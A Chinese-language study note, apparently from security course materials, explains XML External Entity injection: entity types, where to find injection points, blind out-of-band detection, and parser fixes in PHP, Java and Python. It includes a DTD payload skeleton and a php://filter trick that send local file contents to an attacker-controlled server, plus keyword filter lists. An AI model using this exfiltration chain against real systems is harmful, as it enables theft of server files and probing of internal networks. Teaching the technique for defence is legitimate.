---
tags: [安全, Web, 待核对]
---

# XXE 外部实体注入

XXE（XML External Entity）是应用接收 XML 后交给解析器展开、却没有禁用外部实体，使 `DOCTYPE` 里声明的实体把服务器本地文件或内网资源的内容读进响应的漏洞。

## 实体在解析阶段被替换成文件内容

XML 是传输和存储数据的格式语言，与 JSON 同类，区别只是用标签层级表达键值；它由声明、DTD（`DOCTYPE` 段，可选）和文档元素组成。后端取值时必然要解析，解析器遇到 `&名;` 这样的实体引用，就把实体声明里的内容填回该位置——这是 XXE 的全部成因。

有回显的读文件只用两条声明：以 `<!DOCTYPE 根名 [` 开一个内部 DTD，用 `<!ENTITY 名 SYSTEM "file:///<目标文件路径>">` 把实体指向本地文件，再在文档元素里用 `&名;` 引用它。声明了却不引用，解析器不会去读，请求还可能直接 500，这是「payload 没反应」最常见的原因之一。

能走多远取决于解析器的协议处理器：`file`、`http`/`https` 是通用项，PHP 原生解析器还认 `php://filter`、`expect://` 这类封装协议。读文件只是下限，把地址换成内网 IP 就是探端口、探服务，与 [[SSRF 服务端请求伪造]] 的落点重合，只是成因相反——SSRF 缺的是地址过滤，XXE 缺的是实体加载开关。

## 普通实体、参数实体与外部 DTD 的分工

- **普通实体**：声明后由文档元素里的 `&名;` 引用，内容最终落进响应，适合有回显场景。
- **参数实体**：声明写成 `<!ENTITY % 名 SYSTEM "…">`，引用写成 `%名;`，且只能在 DTD 内部使用。这是盲注的支点——它能在 DTD 里被展开，从而把「下一步要请求的地址」拼装出来。
- **外部 DTD**：`%remote` 这类参数实体用 `SYSTEM` 指向自己服务器上的 `test.dtd`，payload 里写一句 `%remote;` 引进来，真正的攻击代码留在那个文件里。好处是核心逻辑不进目标流量，改 DTD 等于改 payload，调路径不用重发请求，也更不容易被流量规则命中。

## 黑盒只认两处特征：请求体和 Content-Type

可下手的信号只有两个：请求体本身就是 XML，或 `Content-Type` 写的是 `application/xml`、`text/xml`、`application/soap+xml` 一类。抓包历史里按 `xml` 关键字筛一遍，比逐个点开请求快得多。

看到 JSON 接口就强改类型（请求体换成 XML、`Content-Type` 同步改、再补一个引用实体的标签）属于碰运气：教材认为这条路成功率很低，能成往往是因为页面 JS 里本来就有接收 XML 的代码和接口地址。实体只定义不引用，是这一步最容易翻的车。

入口不止数据提交：[文件上传](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)后由插件解析或预览时（Office 文档、SVG 这类容器内嵌 [XML](https://developer.mozilla.org/zh-CN/docs/Web/XML/XML_introduction)），文件里的实体同样会被执行。

## 白盒靠解析函数反查调用链

XXE 的功能特征很弱，无法靠「哪个功能会用到 XML」去猜，只能从函数入口反推。PHP 侧的可疑函数是 `simplexml_load_string`、`simplexml_load_file`、`DOMDocument::loadXML`；取原始请求体常配 `file_get_contents('php://input')`，中间夹一层编码再解码不影响结论。

追法是固定的：搜函数命中若干处 → 逐个看它拿什么当输入 → 用 IDE 的「查找用法 / 转到声明」往上找调用者，直到落在一个能直接请求的文件上（回调、通知类接口尤其常见），把路径拼到站点地址访问，[[抓包技术与协议分析|抓包]]发载荷。

代码层只有三句话：发的是 XML、收的时候用 XML 解析函数、没有过滤；落到审计清单上见 [[XXE 与 SSRF]]。

## 无回显先用带外确认请求发出去了

页面没内容只有三种可能：根本没有漏洞、有漏洞但没回显、payload 写错。分不清这三者，后面做什么都没意义。

判断靠 OOB：把参数实体的 `SYSTEM` 值换成 `<平台分配的域名>` 或 `http://<自建服务器>:<端口>/`，发出后看解析平台的记录或自己 HTTP 服务的访问日志。自建监听用 `python -m http.server <端口>` 就够，日志里出现来源地址即说明解析器把实体当 URL 请求了。

分工要记清：带外查询只回答「有没有」，真正把数据搬出来的是外部实体。[[DNS 带外注入]] 与 [[不回显带外通信]] 讲的是同一套信道，换的只是触发器。

## 把文件内容拼进回连 URL

无回显的链路是分层的：`%file` 读目标文件 → `%remote` 加载自己服务器上的 `test.dtd` → 该 DTD 里再用一个参数实体，把「声明一个指向 `http://<自建服务器>/get.php?file=<内容>` 的普通实体」这段声明整段展成字符串 → payload 里 `&send;` 一引用，解析器就去请求那个地址 → 服务器上的 `get.php` 收到 `file` 参数写进文件。

结构骨架大致如此：

```
<!DOCTYPE 根名 [
  <!ENTITY % file SYSTEM "file:///<目标文件路径>">
  <!ENTITY % remote SYSTEM "http://<自建服务器>/test.dtd">
  %remote;
  %all;
]>
```

远程 `test.dtd` 里，`%all` 的定义就是把内层 `<!ENTITY send SYSTEM '…%file;…'>` 连同地址一起生成出来；`%file;` 必须写在那条 URL 里，展开后的内容才会跟着请求一起出去。顺序不能乱：`%remote;` 要在 `%all;` 之前，`%file;` 要在 `%all` 的定义被读到之前已经有值。

这一步的坑几乎全在拼接上：DTD 里的地址末尾多敲一个空格，`get.php` 收到的就是被空格断开的两个地址；文件内容自带空格或换行，塞进 URL 参数同样会被截断。解法是换协议——用 `php://filter/convert.base64-encode/resource=<目标文件路径>` 先把内容编码再带出，落地后解码还原。路径目录写错也会表现成「读不到」，改对目录才通。

## 危害边界与修复位置

原生态写法一般止于文件读取和内网探测；命令执行、代码执行基本来自第三方解析库或框架自身的问题，用原生函数写出来的点很少见。

修复从解析器开关下手：PHP 用 `libxml_disable_entity_loader(true)`（PHP 8 已废弃，因为新版 libxml 默认就不加载外部实体）；Java 用 `dbf.setExpandEntityReferences(false)`，实践中再加 `disallow-doctype-decl` 特性整体禁掉 DOCTYPE 更彻底；Python 用 `etree.XMLParser(resolve_entities=False)`。兜底是在入口过滤 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`PUBLIC` 这些关键词。

来源：第 59 天讲义；第 59 天视频笔记。

## 关联

- **对比** [[SSRF 服务端请求伪造]]：两者都借 `file://`、`http://` 协议处理器读内网与本地文件，区别在成因：SSRF 是后端不校验用户给的地址，XXE 是解析器没关外部实体开关。
- **对比** [[DNS 带外注入]]：同为无回显时借外部信道带出数据，那篇用 `load_file()` 把库名拼进 UNC 主机名触发解析，本篇靠参数实体 `%remote` 加载远程 DTD 再拼进回连地址。
- **上位** [[不回显带外通信]]：带外三前提是目标能出网、有独立观测点、结果能编码进域名或 URL，正是无回显 XXE 把参数实体 `SYSTEM` 指向自建服务器时要验证的东西。
- **后续** [[XXE 与 SSRF]]：机制清楚后进白盒，按 dom4j、`DocumentBuilderFactory` 等类名搜解析点回推调用链，再用报文是 XML、未关 doctype、结果可见三条筛候选。

[[安全|返回安全]]

![[安全概念索引#解析器与对象构造|专题导航]]
